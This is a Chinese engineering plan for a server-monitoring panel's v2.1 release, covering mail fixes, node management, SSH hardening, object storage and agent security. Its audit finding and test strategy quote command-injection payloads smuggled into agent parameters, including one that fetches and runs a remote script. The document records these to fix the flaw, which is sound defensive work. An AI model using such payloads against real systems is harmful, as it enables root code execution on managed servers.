# Northland Monitor v2.1 计划文档（需求拆解 / 实施方案 / 排期）

> 状态：**实施中 / 主体已落地**（2026-12-10 第一轮施工完成，见「实施进度」）
> 基线：`master @ 7bb8606`（2026-10-30）
> 范围：邮件通道、节点生命周期、安全加固（fail2ban/SSH）、对象存储、内网加速、Agent 安全、多系统适配、前端重构、运维名单

---

## 实施进度（2026-12-10）

| 工作包 | 状态 | 落地内容 |
| --- | --- | --- |
| WP-0 迁移与配置 | ✅ | `src/migrations.js` 基于 `PRAGMA user_version`（v1 基线 → v2 节点/动作扩展 → v3 `mail_log` → v4 对象存储）；`db.js` 播种改为「键不存在或为空才写、绝不覆盖非空」；`lib/secret.js` AES-256-GCM 加密敏感配置；`lib/ratelimit.js` 限流；`trust proxy` 只信回环 |
| WP-1 邮件链路 | ✅ | `services/mailer.js` 统一发信 + 逐收件人单发 + `mail_log` 落库 + `verify/sendTest/status`；`scripts/mail-diagnose.cjs`；面板「邮件通知」页含通道状态与测试按钮；`Settings.jsx` 修正邮箱切分正则 |
| WP-2 节点生命周期 | ✅ | `PATCH/DELETE /servers/:id`、`POST /servers/:id/rotate-token`、`POST /servers/batch`；字段 `grp/tags/note/enabled/ip_*/caps/deleted_at`；前端节点管理按钮组 |
| WP-2b IP 采集展示 | ✅ | Agent `netAddr{all,internal,public}`；主控 `maskIp`（level1 只露网段，level2 完整）；总览卡片与详情页展示 |
| WP-3 fail2ban / SSH 加固 | ✅ | Agent 新动作 `fail2ban.jail`、`ssh.harden`（`sshd -t` 校验 + `systemd-run --on-active` 自动回滚）、`ssh.confirm` |
| WP-4 七牛对象存储 | ✅ | `services/qiniu.js`（rsf 列桶、list、move 软删到 `_trash/`、签名下载、fusion 刷新、usage）；`/api/storage/*`；前端「对象存储」页 + 设置页七牛 tab |
| WP-5A 长轮询命令通道 | ✅ | `GET /api/agent/commands?wait=25` + `UPDATE ... WHERE status='approved'` 原子领取 + 3 分钟 `reapStale`；Agent 拆 `reportTick` / `commandLoop` |
| WP-5B 内网组网 | ⛔ 取消 | 无组网条件 |
| WP-6 Agent 加固 | ✅ | `execFile` 替代 `sh -c`；服务 / PM2 / jail / IP 精确白名单；`tailFile`、`disk.cleanup` 改纯 `fs`；`file.read/download` 分块 256 KB |
| WP-7 多系统适配 | 🟡 部分 | `detectProfile()` 区分 systemd / openrc，`ALLOWED_OPENRC` 白名单已就绪；四类发行版的安装脚本与真机验证待补 |
| WP-8 前端 | 🟡 部分 | 存储页、节点管理、IP 展示、邮件诊断已做；`NodeDetail` 拆分与虚拟滚动、CSS 合并未做 |
| WP-9 运维名单 | ✅ | `PATCH /operators/:id`、至少一名 admin 校验、level1 只读展示 |
| 测试 | ✅ | `server/test/agent-guard.cjs`（39 项注入回归）、`server/test/smoke.cjs`（43 项 API 冒烟） |

---

## 0. 一句话结论

v2.0 的骨架（主控 + 无入站 Agent + 审批链 + 审计）可复用，但**邮件链路是坏的（配置播种 + 收件人解析 + 无回执）**，**Agent 动作执行存在一条可被普通运维账号触发的 root 命令注入**，其余是能力缺失与工程债。v2.1 分 4 个里程碑推进，M0 先止血。

### 0.1 已确认决策（2026-12-10）

| 议题 | 结论 | 对计划的影响 |
| --- | --- | --- |
| 邮件服务商 | 腾讯企业邮免费版，与 v1.0（`H:\chengxuyuanma\monitor`）同一账号，v1.0 实测可外发 | **排除域名 / SPF / 企业邮策略问题**；根因锁定在 v2.0 的「配置播种 + 收件人解析」，见 3.1 |
| 收件人 | 保留现有名单（northland@ / morzane_work@foxmail.com / wzhuser2021@163.com） | 必须修 `Settings.jsx` 正则，否则含字母 `s` 的地址会被永久写坏 |
| 组网 | 暂无，短期不引入 | **WP-5 方案 B 取消**，只做方案 A（应用层长轮询 + 分块传输），省 3 人日 |
| 七牛账号 | 用子账号（RAM），bucket 动态发现 | 不硬编码桶名：新建桶后面板自动出现，无需改代码 |
| 节点规模 | 5–10 台 | 不引入消息队列；SQLite WAL + 单进程长轮询足够 |
| 终端系统 | 先只做 Linux | **WP-7 收窄为 4 个发行版族**，去 macOS / Windows，省 4 人日 |

---

## 1. 现状问题清单（作为计划的输入）

### P0-0 · Agent 动作存在 root 命令注入（最高优先级）

`server/install/agent.js` 里所有动作都用 `sh()` 拼 shell 字符串：

```js
// agent.js:451 / 455 / 459 / 463 / 472 / 482
'log.tail': { run: async (p) => sh(`tail -n ${lines} ${JSON.stringify(p.path)}`, 15000) }
'service.restart': { run: async (p) => sh(`systemctl restart ${JSON.stringify(p.unit)}`, 60000) }
```

`JSON.stringify()` 只解决"引号闭合"，**不阻止双引号内的 `$(...)` 与反引号展开**。而参数校验只做前缀匹配（`inWhitelist` 用 `startsWith`）：

| 动作 | 校验 | 可用载荷 | 是否需要审批 |
| --- | --- | --- | --- |
| `log.tail` | 前缀 `/var/log/` + 无 `..` | `path: "/var/log/$(curl x.sh|sh).log"` | **否**（在 `READONLY_ACTIONS` 内，自动批准） |
| `service.restart` | `startsWith('xuanjian-')` | `unit: "xuanjian-$(id)"` | 是 |
| `disk.cleanup` | 前缀 `/tmp/` 等 + 结尾 `/` | `target: "/tmp/$(id)/"` | 是 |

后果：**任意一个 level 1「只读运维」账号，无需审批，即可在所有纳管节点上以 root 执行任意命令。**
→ M0 必修：`sh()` 改为 `execFile(cmd, args[])`，不经过 shell；白名单改精确匹配/白名单正则；`log.tail` 改用 `fs` 读取或 `tail --` 结束选项解析。

### 邮件（本次主诉问题）

四条原因，互相独立，需全部修：

1. **收件人列表被前端正则写坏**（`web/src/pages/Settings.jsx:39`、`:245`）
   源码 `/[,;\\s]+/` 实际正则等价 `[,;\\s]+`，会按 **反斜杠和字母 s** 切分。实测 `'studio@x.com'.split(/[,;\\s]+/)` → `["", "tudio@x.com"]`。带 `s` 的邮箱每次「保存」都被切碎一次，坏值写回 `report.recipients`，SMTP 侧直接 RCPT 拒绝。
2. **配置播种只做一次，补 `.env` 不再生效**（与 v1.0 的关键差异）
   - v1.0 `H:\chengxuyuanma\monitor\server.js:19-27` 把 `host: 'smtp.exmail.qq.com' / port: 465 / secure: true` **硬编码**，只从 env 取 `SMTP_USER / SMTP_PASS`；
   - v2.0 把 host/port 也搬进 `settings` 表（`db.js:158-160`），而播种逻辑是 `if (!getSettingStmt.get(k)) setSettingStmt.run(...)`（`db.js:170-172`）——**只在首次启动且该键不存在时写一次**。v1.0 的 `.env` 只有 `PORT / AUTH_PASSWORD / SMTP_USER / SMTP_PASS`，**没有 `SMTP_HOST`、没有 `NOTIFY_EMAILS`**；若服务器上的 v2.0 `.env` 沿用同一份，则：
     - `smtp.host` 落库为 `''` → `notifyTransport()`（`alerter.js:14`）返回 `null` → 告警邮件走 `console.log` 跳过，一封都不发；
     - `notify.emails` 落库为 `''` → `notifyEmail()` 在 `alerter.js:58` 直接 `return`；
     - `report.recipients` 落库为 `''` → `recipients()` 回退空 → 发报告时返回"未配置收件人"。
   - 仓库里的 `scripts/sync-smtp.sh:13` 给 host 兜了 `||'smtp.exmail.qq.com'`，**这个兜底恰恰是应用本身缺的**，说明该坑已被踩过一次。
   - 结论：域名侧无需整改；**必须把播种改成"每次启动用 env 补空值"（只填空，不覆盖用户手改），或在 `.env.example` 里显式声明 `SMTP_HOST / NOTIFY_EMAILS` 并做启动校验**。
3. **多收件人合并成一次发送**（v1.0 是逐封单发）
   - v1.0 `server.js:361` `to: email`，一封信一个收件人，某地址被拒不影响其它人；
   - v2.0 `alerter.js:68` 与 `reporter.js:314` 都是 `to: to.join(',')`。只要列表里混入一个被正则写坏的地址（如 `tudio@x.com`），服务商对该 RCPT 返 550，**实际只投递了干净的地址**——正好表现为"只有发件箱自己收到"。
   - 修法：逐收件人单独发 + 收集 `accepted/rejected`。
4. **失败完全静默**：`alerter.js:78-80` 与 `reporter.js:324-327` 只 `console.error(e.message)`；`notifyEmail` 拿到的 `accepted/rejected` 数组被整段丢弃，`mail_log` 不存在。用户侧只表现为"没收到"。
附带：`From` 硬编码显示名「北域监控」、无 `replyTo`、无退订、无重试、无抑制列表。

### 其他已确认缺陷（承接上一轮代码评审）

| 编号 | 问题 | 位置 |
| --- | --- | --- |
| B1 | 日报在 `report.hour<8` 时每分钟重发（UTC/本地日期混用） | `reporter.js:320` vs `:351` |
| B2 | 周报卡片恒显示"近 24 小时" | `reporter.js:148` |
| B3 | 节点复线后 `server.offline` 告警永不 resolve | `alerter.js`（无 resolve 调用） |
| B4 | 动作卡死 `running`，无超时回收 | `routes/agent.js:121` |
| B5 | 只读运维可审批/驳回动作（`requireAuth` 而非 `requireAdmin`） | `api.js:224,239` |
| B6 | `reject` 不校验状态，可改写已完成动作 | `api.js:239` |
| B7 | 指标查询把全量行读进内存再抽样（720h ≈ 25 万行/次） | `api.js:113-124` |
| B8 | 默认 `0.0.0.0:3002`，与文档 `127.0.0.1:3004` 不一致 | `index.js:23-24` |
| B9 | `/api/health` 公开且回显 DB 绝对路径 | `index.js:66` |
| B10 | `trust proxy: true` 全开，审计 IP 可伪造 | `index.js:29` |
| B11 | 上报时 `JSON.parse(params)` 无保护，一条脏数据打挂整条上报 | `routes/agent.js:117` |
| B12 | 删除运维只校验"至少 1 名运维"，不校验"至少 1 名管理员" | `api.js:294` |
| B13 | 登录接口无限流；`send-code` 可对名单内邮箱轰炸；错误信息可枚举运维邮箱 | `api.js:28`, `auth.js:40` |
| B14 | `parseCookies` 未捕获 `decodeURIComponent` 异常 → 畸形 Cookie 使该浏览器永久 401 | `auth.js:24` |
| B15 | 无 schema 迁移机制（只有 `CREATE TABLE IF NOT EXISTS`），加列会静默失败 | `db.js:139` |

### 工程债

- `agent/agent.js` 与 `server/install/agent.js` 完全同哈希（`BA20AF…`）但无同步机制。
- `scripts/_s2`、`scripts/_tmp` 是重复拷贝；11 个临时排查脚本未入库。
- 前端：无路由（state 路由，刷新丢深链）、`NodeDetail.jsx` 795 行单文件、`/api/servers` 双重轮询、5 个 CSS 文件并存、无 ErrorBoundary / 无骨架屏 / 无虚拟滚动。
- `server` 无 `package-lock.json`，无 lint / 无测试 / 无 CI。

---

## 2. 需求拆解（你提的 10 条 → 可执行工作包）

| # | 你的需求 | 工作包 | 归属里程碑 |
| --- | --- | --- | --- |
| R1 | 邮件收件人收不到，只有发件箱自发自收 | WP-1 邮件通道重构 + 诊断 | M0 |
| R2 | 增删节点 | WP-2 节点生命周期 | M1 |
| R3 | 一键配置 fail2ban 与 SSH 规则 | WP-3 安全加固向导 | M2 |
| R4 | 前端显示节点 IP | WP-2b IP 采集与展示 | M1 |
| R5 | 七牛 CDN 桶管理（对象存储） | WP-4 对象存储模块 | M2 |
| R6 | 文件/目录查询走公网+SSH，想用组网加速 | WP-5 命令通道与内网加速 | M1 |
| R7 | Agent 监控安全性 | WP-6 Agent 加固（含 P0-0） | M0 + M3 |
| R8 | 各终端系统适配 | WP-7 多发行版/多系统 | M3 |
| R9 | 优化前端 | WP-8 前端重构 | M1–M3 贯穿 |
| R10 | 管理 operator 名单与邮箱 | WP-9 运维名单重构（含 B5/B12） | M1 |

---

## 3. 各工作包实施方案

### WP-1 · 邮件通道（M0，最高优先）

**目标**：任意公网邮箱（QQ/163/Gmail/企业邮）都能稳定收到告警与日报；失败必须可见、可追。

1. **抽出统一发信层** `server/src/services/mailer.js`
   - 单一 `sendMail({to, subject, text, html, attachments, kind})`，`transport` 只建一次并复用（当前每次新建，35 次/天的日报+告警会反复握手）。
   - 记录 nodemailer 返回的 `accepted / rejected / pending / response / messageId`。
2. **新增 `mail_log` 表**（配合 WP-0 迁移框架）
   ```sql
   CREATE TABLE mail_log (
     id INTEGER PRIMARY KEY, kind TEXT, to_addr TEXT, accepted TEXT, rejected TEXT,
     response TEXT, message_id TEXT, error TEXT, created_at INTEGER
   );
   ```
3. **统一邮箱解析工具** `src/lib/emails.js`：`parseEmails(str)` 用 `/[,;\s]+/`（正斜杠一次），前后端共用同一份实现（前端从后端能力接口取校验结果，避免两份正则漂移）。修掉 `Settings.jsx:39,245`。
4. **设置页加「发送测试邮件」**：对每个收件人**单独发一封**（不 Join，避免一人被拒全体失败），回显每个人的 `accepted/rejected` 与服务商原始应答码。
5. **诊断脚本** `scripts/mail-diagnose.cjs`（在服务器上跑）
   - 逐条 `RCPT TO` 握手，打印 `250/550/551/554`；
   - 输出 `From`、`envelope.from`、认证账号是否一致；
   - 提示域名侧检查项：`_dmarc`、`<selector>._domainkey`、SPF `include:spf.mail.qq.com`。
6. **域名侧整改（需你在 DNS 侧操作，我方给指令）**
   - SPF：`v=spf1 include:spf.mail.qq.com ~all`
   - DKIM：按企业邮控制台给出的 selector 配置
   - DMARC：`v=DMARC1; p=none; rua=mailto:dmarc@xuanjian.top`
   - 若企业邮确认不放开外发：切换到「阿里云邮件推送 / Resend / SendGrid」通道，`mailer.js` 里做成 provider 可切换（`smtp | aliyun | resend`）。
7. **健壮性**：失败退避重试 3 次（1m/5m/15m）；连续 5 次失败写入 `mail_log` 并在面板顶部挂持久横幅「邮件通道异常」。

**验收**：用 3 个不同域（qq.com / 163.com / gmail.com）+ 发件箱自身各发一封，全部 `accepted`；故意写错一个域名，页面明确显示该收件人 `rejected` 及应答码；`mail_log` 有完整记录。

**工时**：3 人日（含诊断联调）。

---

### WP-0 · 基础设施（M0，所有后续工作的前置）

1. **Schema 迁移框架**：`db.js` 引入 `PRAGMA user_version` + `migrations/001_init.sql …`，启动时顺序执行、事务包裹、失败回滚。解决 B15，否则后面所有加列都做不了。
2. **配置强校验**：`.env` 缺失或 `PORT/HOST/DB_FILE` 未设置 → 打红字并 `process.exit(1)`，禁止回落到 `0.0.0.0:3002`（B8）。
3. **安全响应头 + 限流**：`trust proxy: 'loopback'`（B10）；`/api/auth/*` 加 IP+邮箱双维度限流（10 次/10 分钟，B13）；`/api/health` 去掉 `db` 字段（B9）。
4. **健壮性**：`parseCookies` try/catch（B14）；`JSON.parse(params)` try/catch（B11）；动作 `running` 超 5 分钟自动置 `failed` 并允许重新下发（B4）。
5. **唯一 Agent 源**：只保留 `agent/agent.js`，`server/install/agent.js` 由 `npm run build:agent` 复制生成并校验哈希；删 `scripts/_s2`、`scripts/_tmp`。

**工时**：3 人日。

---

### WP-2 · 节点生命周期（M1）

现状只有"Agent 自动注册 + 改 label/note + 删除"，缺"手动纳管 / 停用 / 分组 / 批量"。

| 能力 | 接口 | 说明 |
| --- | --- | --- |
| 手动登记节点 | `POST /api/servers` | 只登记 IP/名称/分组，状态 `pending`，等 Agent 用绑定 Token 认领 |
| 编辑 | `PUT /api/servers/:id` | `label/note/group/tags/enabled/ipHint` |
| 停用/启用 | `PATCH` 同上 | 停用后拒收回报（403），保留历史，前端灰显 |
| 批量 | `POST /api/servers/batch` | `action: delete|disable|enable|group`，需 admin |
| 删除 | `DELETE /api/servers/:id` | 软删 + 级联清 metrics/actions/alerts/install_tokens，**并吊销 Agent Token** |
| 令牌轮换 | `POST /api/servers/:id/rotate-token` | 作废旧 token，返回新 token 供 Agent 拉取 |

Schema：`servers` 增加 `grp TEXT`、`tags TEXT`、`enabled INTEGER DEFAULT 1`、`ip_internal TEXT`、`ip_public TEXT`、`ip_last_seen TEXT`、`caps TEXT`（能力声明 JSON）、`deleted_at INTEGER`。

前端：节点列表多选 + 批量操作条 + 分组筛选 + 状态列（在线/离线/停用/待认领）。

**工时**：4 人日。

---

### WP-2b · 节点 IP 采集与展示（M1）

- Agent 侧采集 `os.networkInterfaces()`：过滤 `lo`、`docker*`、`veth*`、`br-*`，区分私网（RFC1918）与公网，上报 `ip_internal: []`、`ip_public: []`。
- 主控侧兜底：上报请求的 `req.socket.remoteAddress`（配合 `trust proxy: 'loopback'` 取真实接入 IP）写入 `ip_last_seen`。
- 展示：节点卡片显示"接入 IP + 内网 IP"，列表可复制、可点击复制 SSH 命令模板。
- 脱敏：完整公网 IP 仅 admin 可见；level 1 显示 `115.190.***.**`。

**工时**：1.5 人日。

---

### WP-5 · 命令通道与内网加速（M1，解决"文件查询慢"）

先澄清一个事实：**现在的文件浏览并不是走 SSH**，而是"面板 → 主控 → Agent 下次心跳拉取动作 → 本机 `fs` 执行 → 回传"。慢的真实原因是：

1. 动作只能搭上报心跳（默认 10s 一次）→ 单次请求平均 5s、最坏 10s；
2. 前端 `runReadonly` 每秒轮询一次 `GET /api/actions/:id`，最多 25 次（`NodeDetail.jsx:73-82`）；
3. `file.download` 走 base64 塞在动作 `output` 里（1MB 上限 + 33% 膨胀），且 `actions.output` 字段落库。

所以**不引入组网也能把延迟从秒级降到毫秒级**，方案分两层：

**方案 A（首选，M1）：应用层命令通道**
- 新增 `GET /api/agent/commands?wait=25` 长轮询端点：无任务时挂起 25s，有任务立刻返回；Agent 主循环改为「上报指标 / 长轮询命令」两条独立协程。
- 命令按 `command_id` 做请求-响应配对，前端 `GET /api/commands/:id` 改为 SSE 或 200ms 短轮询（有结果立即返回）。
- 文件传输改**分块**：`file.list` 支持 `offset/limit` 分页；`file.read` 支持 `range`；`file.download` 改 `POST /api/agent/file-chunk` 流式回传（≤256KB/块，主控落临时文件后前端直下），彻底绕开 `actions.output`。
- 预期：目录列表 P95 从 ~5s → <300ms。

**方案 B（已取消，2026-12-10）：组网直连**
- 经确认当前无 WireGuard / Tailscale / ZeroTier 环境，短期不引入组网。**本工作项从计划中移除**，全部押在方案 A 上。
- 若未来需要（如大文件批量同步、日志实时流），再按以下硬约束补做：`bind` 必须显式绑定组网网卡地址（**不允许 0.0.0.0**）、必须 mTLS 或 HMAC 签名、systemd 加 `IPAddressAllow` 限定源网段。
- 注：Agent 主动出站长轮询本身不需要改任何防火墙，是当前无组网条件下的最优解。

**工时**：5 人日（仅方案 A）。

---

### WP-3 · 一键 fail2ban / SSH 加固（M2）

**核心风险是把自己锁在门外**，因此设计原则：**预览 → 备份 → 应用 → 校验 → 限时自动回滚**。

新增动作（全部需 admin 审批 + 二次确认）：

| 动作 | 参数 | 实现要点 |
| --- | --- | --- |
| `fail2ban.policy.set` | `{ sshd: {enabled, maxretry, findtime, bantime, ignoreip[]}, recidive: bool }` | 渲染 `/etc/fail2ban/jail.local` 模板（**只写带 `# BEGIN northland` 标记的块**，不动用户手写内容），`fail2ban-client -t` 语法校验，失败自动还原备份 |
| `fail2ban.jail.status` | `{jail}` | 只读，展示当前 banned 列表 |
| `ssh.harden` | `{ passwordAuth: false, permitRootLogin: 'prohibit-password', port: 22, allowUsers: [], maxAuthTries: 3 }` | 写 `/etc/ssh/sshd_config.d/99-northland.conf`（不动主配置），`sshd -t` 校验 |
| `ssh.apply` | `{}` | `systemctl reload sshd` + **10 分钟内未在面板点「我已确认」则自动回滚**（见下） |
| `ufw.apply` | `{ allow: [22, 80, 443], defaultIn: 'deny' }` | 先 ensure 当前 SSH 端口已放行再加 default deny，顺序不可颠倒 |

**防锁死机制**（必须实现，否则不上线）：
1. 应用前把原文件复制到 `/var/backups/northland/<ts>/`；
2. 写一个 `systemd-run --on-active=600` 的一次性回滚 timer，脚本内容是"还原备份 + reload"；
3. 面板在「安全加固」页显示倒计时横幅 + 「确认保留」按钮 → 调用 `ssh.confirm` 取消 timer；
4. 若 10 分钟内无人确认 → 自动回滚，告警邮件通知。

**验证**：在一次性 VPS 上跑 6 个用例（改端口、禁密码、加 AllowUsers、错误配置、回滚触发、网络中断）。

**前端**：节点详情新增「安全加固」Tab —— 勾选式向导 + **配置差异预览（diff）** + 风险提示 + 倒计时确认条。

**工时**：7 人日（含演练）。

---

### WP-4 · 七牛对象存储 / CDN 管理（M2）

**后端** `server/src/services/qiniu.js`
- 鉴权：AK/SK 用 **AES-256-GCM** 加密后存 `settings`，密钥来自 `env.SECRET_KEY`；接口只回显 `AK 前 6 位 + ****`。
- **账号选型：用子账号（RAM），不用主账号。** 理由：披露面收敛（面板、日志、备份里只有子账号 AK/SK）、可随时吊销不影响其它业务、可按桶前缀授权。
- **桶列表不落库、不硬编码**：每次进入页面调 `GET /buckets`（七牛 `rsf` 的 buckets 列举）实时拉取账号可见的全部空间，与 `storage_buckets` 表里的备注/私有标记做左连接合并。这样**你在七牛控制台新建一个桶，面板刷新就出现，不需要改代码、不需要重启**，天然满足"灵活添加 CDN 桶"。
- 子账号策略模板（按前缀授权，新增同前缀桶自动生效）：
  ```json
  {
    "Statement": [
      { "Effect": "Allow", "Action": ["rs:*", "rsf:*"], "Resource": ["northland-*"] },
      { "Effect": "Allow", "Action": ["fusion:*"], "Resource": ["*"] }
    ]
  }
  ```
  桶命名统一用 `northland-` 前缀（如 `northland-cdn`、`northland-static`、`northland-backup`），后续加桶只改前缀一致即可。
- 能力矩阵：

| 功能 | 七牛 API | 权限 |
| --- | --- | --- |
| 桶列表 / 用量 | `rsf` / `stat` | level 1 可读 |
| 文件列表（前缀 + 分页） | `rsf` `listPrefix` `marker` | level 1 |
| 搜索 / 详情 | `stat` | level 1 |
| 上传（含覆盖） | `rs-put` / 表单上传 | admin |
| 删除 / 批量删除 | `rs-delete` | admin + 二次确认 |
| 私有空间签名 URL | `privateDownloadUrl`（TTL 可配） | level 1 |
| CDN 刷新 / 预热 | `fusion` `refreshUrls` | admin |
| 流量 / 命中率统计 | `fusion` `getFlux` | level 1 |

- **软删除**：删除前先 `copy` 到 `_trash/<date>/<key>`（可配保留 7 天），避免误删不可恢复。
- 速率保护：批量删除每批 ≤100，失败清单回执。

**前端**新增一级菜单「对象存储」：左桶列表（含用量条）/ 右文件表格（前缀导航、分页、多选、拖拽上传、图片与文本内联预览、复制外链）。

**工时**：8 人日。

---

### WP-6 · Agent 安全加固（M0 止血 + M3 深化）

| 项 | 现状 | 目标 |
| --- | --- | --- |
| 命令注入 | `sh()` 拼字符串（P0-0） | `execFile` + 参数数组，永不经过 shell；白名单改精确匹配 |
| 传输安全 | token 明文 header，靠 TLS | 保留 TLS，增加**动作签名**：主控用 `HMAC-SHA256(token, id|type|params|ts)` 签名，Agent 验签后才执行 |
| 时效 | 120s（`createdAt`） | 保留 + 加 `nonce` 去重表，防重放 |
| Token 生命周期 | 一次性下发后永久 | 增加轮换（WP-2）、吊销、`agent_version` 过低强制拒绝 |
| 自更新完整性 | `agent.sh` 从主控 curl 下载 js，无校验 | 发布清单带 `sha256`，`agent.sh` 下载后校验不符即中止 |
| 权限收敛 | root + `ProtectSystem=full` | 加 `CapabilityBoundingSet=CAP_NET_RAW CAP_DAC_READ_SEARCH`（最小集）、`ProtectSystem=strict` + 精确 `ReadWritePaths`、`MemoryDenyWriteExecute=yes`、`RestrictAddressFamilies` |
| 日志 | 无轮转 | `logrotate` 配置（10MB × 5） |
| 敏感读 | `ALLOWED_FILE_ROOTS` 含 `/root/`、`/etc/nginx/` | 默认取消 `/root/`，改为显式开关（`allowSensitive: true` 需 admin + 审计） |

**工时**：5 人日。

---

### WP-7 · 多终端 / 多系统适配（M3）

现状只支持 Linux + systemd + `/proc`。改造为**采集器插件 + 能力声明**：

```
agent/collectors/{linux-procfs.js, alpine-openrc.js}
agent/capabilities.js  // { systemd, pm2, fail2ban, disk, net, proc }
```

- 主控按 `caps` 决定前端是否展示某动作（无 systemd 的 Alpine 隐藏 `service.restart`）。
- 支持矩阵（**已确认：先只做 Linux**，macOS / Windows 移出本期）：

| 系统 | 采集 | 动作 | 优先级 |
| --- | --- | --- | --- |
| Ubuntu 22.04 / 24.04 | 全量 | 全量 | P0 |
| Debian 12 | 全量 | 全量 | P0 |
| Rocky / Alma / CentOS Stream 9 | 全量 | 全量（`firewalld` 替代 ufw） | P1 |
| Alpine 3.19（OpenRC） | 全量（`/proc` 已有） | OpenRC 版 restart，无 fail2ban 时隐藏该 Tab | P1 |

- 采集器只需两个实现：`linux-procfs.js`（默认，覆盖上述全部）与 `alpine-openrc.js`（仅替换服务管理部分）。
- 尺寸：5–10 台节点、10s 采集间隔 → 峰值 1 行/秒写入，SQLite WAL 单进程完全够用，不引入队列。
- Alpine 特化：无 `free`/`systemd`，已有 `/proc/meminfo` 兜底；`df -P -k` 可用；`openrc-service` 替代 `systemctl`。
- 系统探测：读 `/etc/os-release` + `command -v systemctl`，不要靠内核字符串猜。

**工时**：3 人日。

---

### WP-8 · 前端重构（贯穿 M1–M3）

| 项 | 现状 | 改造 |
| --- | --- | --- |
| 路由 | `useState` 手动路由，刷新丢页面、无法深链 | `react-router-dom`（或轻量 hash 路由，保持零依赖可选）：`/nodes/:id?tab=logs` |
| 数据层 | 手写 `usePoll` + App 层再 `setInterval` → 双倍请求 | `@tanstack/react-query`：去重、缓存、staleTime、失败重试、`refetchOnFocus` |
| 实时性 | 全量 10s 轮询 | 主控 `GET /api/stream`（SSE）推送 `servers/stats/alerts` 增量；降级回轮询 |
| 组件拆分 | `NodeDetail.jsx` 795 行 | 拆为 `tabs/{Overview,Trends,Logs,Files,Security,Actions}.jsx` |
| 长列表 | 日志/文件全量渲染 | 虚拟滚动（`@tanstack/react-virtual`） |
| 样式 | `app/brand/polish/sidebar/files.css` 五份并存 | 合并为 `tokens.css`（设计变量）+ 组件级 CSS Module |
| 健壮性 | 无 ErrorBoundary、loading 是纯文字 | 全局 ErrorBoundary + 骨架屏 + 空状态插画 |
| 移动端 | 侧栏固定宽度 | 断点 <768px 折叠为底部 Tab Bar，PWA 已就绪可复用 |
| a11y | 无 focus 环、对比度不足 | 补 `:focus-visible`、`aria-label`、对比度 ≥4.5:1 |

**工时**：10 人日（可与 WP-2/3/4 并行，按页面增量迁移）。

---

### WP-9 · 运维名单与邮箱管理（M1）

| 能力 | 接口 | 说明 |
| --- | --- | --- |
| 列表 | `GET /api/operators` | 增加 `last_login_at`、`status` |
| 新增 | `POST /api/operators` | 保留 |
| 编辑 | `PATCH /api/operators/:id` | `name / level / active` |
| 停用（替代删除） | 同上 | 停用即踢掉会话（`sessionFromReq` 已实时校验 `active`） |
| 删除 | `DELETE` | 加"至少保留 1 名 admin"（修 B12） |
| 邀请流 | `POST /api/operators/invite` | 生成 24h 一次性邀请链接，对方自填姓名，避免管理员猜邮箱 |
| 变更邮箱 | `PATCH /api/operators/:id/email` | 需新旧邮箱双确认（各发一封验证码） |
| 权限 | 审批/驳回改 `requireAdmin`（修 B5）；`reject` 加状态守卫（修 B6） |
| 审计 | 全部写 `audit` | 含 before/after 差异 |

**工时**：4 人日。

---

## 4. 里程碑与排期

| 里程碑 | 内容 | 工期 | 出口标准 |
| --- | --- | --- | --- |
| **M0 止血** | WP-0 基础设施、WP-1 邮件、P0-0 命令注入、B1/B3/B4/B5/B6/B11/B12/B14 | 7 人日 | 3 个外部邮箱能收到告警与日报；`log.tail` 注入验证通过（不可执行）；日报不重发 |
| **M1 可用** | WP-2 节点 CRUD、WP-2b IP、WP-5A 命令通道、WP-9 名单、WP-8（路由+数据层） | 15 人日 | 目录浏览 P95 <300ms；节点可增删改停；运维名单可编辑+邀请 |
| **M2 能力** | WP-3 fail2ban/SSH、WP-4 七牛（子账号 + 动态桶）、WP-6 深化 | 19 人日 | 加固向导含自动回滚演练通过；对象存储可传/删/刷新；七牛控制台新建桶后面板自动出现 |
| **M3 扩展** | WP-7 Linux 四发行版适配、WP-8 收尾、B2/B7/B9/B10 清理 | 10 人日 | 4 个发行版采集矩阵通过；前端 5 个页面重构完成 |

累计约 **51 人日**（原 58，取消组网 −3、多系统收窄 −4）。若单人开发约 10–11 周；双人并行（后端 / 前端+Agent）约 6 周。

**依赖顺序**：WP-0 →（WP-1、P0-0）→ M0 验收 → WP-2/WP-9（可并行）→ WP-5A → WP-3/WP-4 → WP-7。

---

## 5. 数据库变更汇总（配合 WP-0 迁移框架）

```sql
-- 001: 基础设施
ALTER TABLE actions ADD COLUMN timeout_at INTEGER;
ALTER TABLE actions ADD COLUMN nonce TEXT;
CREATE TABLE mail_log (...);
CREATE TABLE command_queue (id TEXT PRIMARY KEY, server_id INT, type TEXT,
  params TEXT, status TEXT, output TEXT, created_at INT, expires_at INT);
CREATE INDEX idx_actions_running ON actions(status, created_at);

-- 002: 节点
ALTER TABLE servers ADD COLUMN grp TEXT;
ALTER TABLE servers ADD COLUMN tags TEXT;
ALTER TABLE servers ADD COLUMN enabled INTEGER DEFAULT 1;
ALTER TABLE servers ADD COLUMN ip_internal TEXT;
ALTER TABLE servers ADD COLUMN ip_public TEXT;
ALTER TABLE servers ADD COLUMN ip_last_seen TEXT;
ALTER TABLE servers ADD COLUMN caps TEXT;
ALTER TABLE servers ADD COLUMN deleted_at INTEGER;

-- 003: 运维
ALTER TABLE operators ADD COLUMN last_login_at INTEGER;
ALTER TABLE operators ADD COLUMN invited_at INTEGER;
CREATE TABLE operator_invites (token_hash TEXT PRIMARY KEY, email TEXT, level INT, expires_at INT);

-- 004: 存储
CREATE TABLE storage_buckets (id INTEGER PRIMARY KEY, name TEXT UNIQUE, region TEXT,
  private INTEGER, note TEXT, created_at INT);
```

---

## 6. 安全基线（v2.1 完成后应满足）

- Agent 侧**不经过 shell** 执行任何命令；白名单精确匹配。
- 所有动作**签名 + nonce 去重 + 120s 时效**三件套。
- 破坏性动作（删除节点、删除文件、SSH 加固、批量操作）→ admin + 二次确认 + 可回滚。
- 面板：`trust proxy: 'loopback'`、CSP、`X-Content-Type-Options`、`Referrer-Policy`、登录限流、会话 24h、Cookie `HttpOnly+Secure+SameSite=Lax`（现状已满足后三项）。
- 密钥（SMTP PASS、七牛 AK/SK）落库前 AES-256-GCM 加密，密钥不落库。

---

## 7. 测试策略

- **单元**：`parseEmails`、`safeFilePath`、`sh` 参数化、fail2ban 模板渲染、七牛签名。用 `node:test`，零新依赖。
- **集成**：`better-sqlite3` 内存库 + `supertest` 跑 API 冒烟（登录 → 建节点 → 提交动作 → 审批 → 结果）。
- **安全回归**：注入用例集（`$(id)`、反引号、`;`、`\n`、`../`、超长参数）作为 CI 必过项。
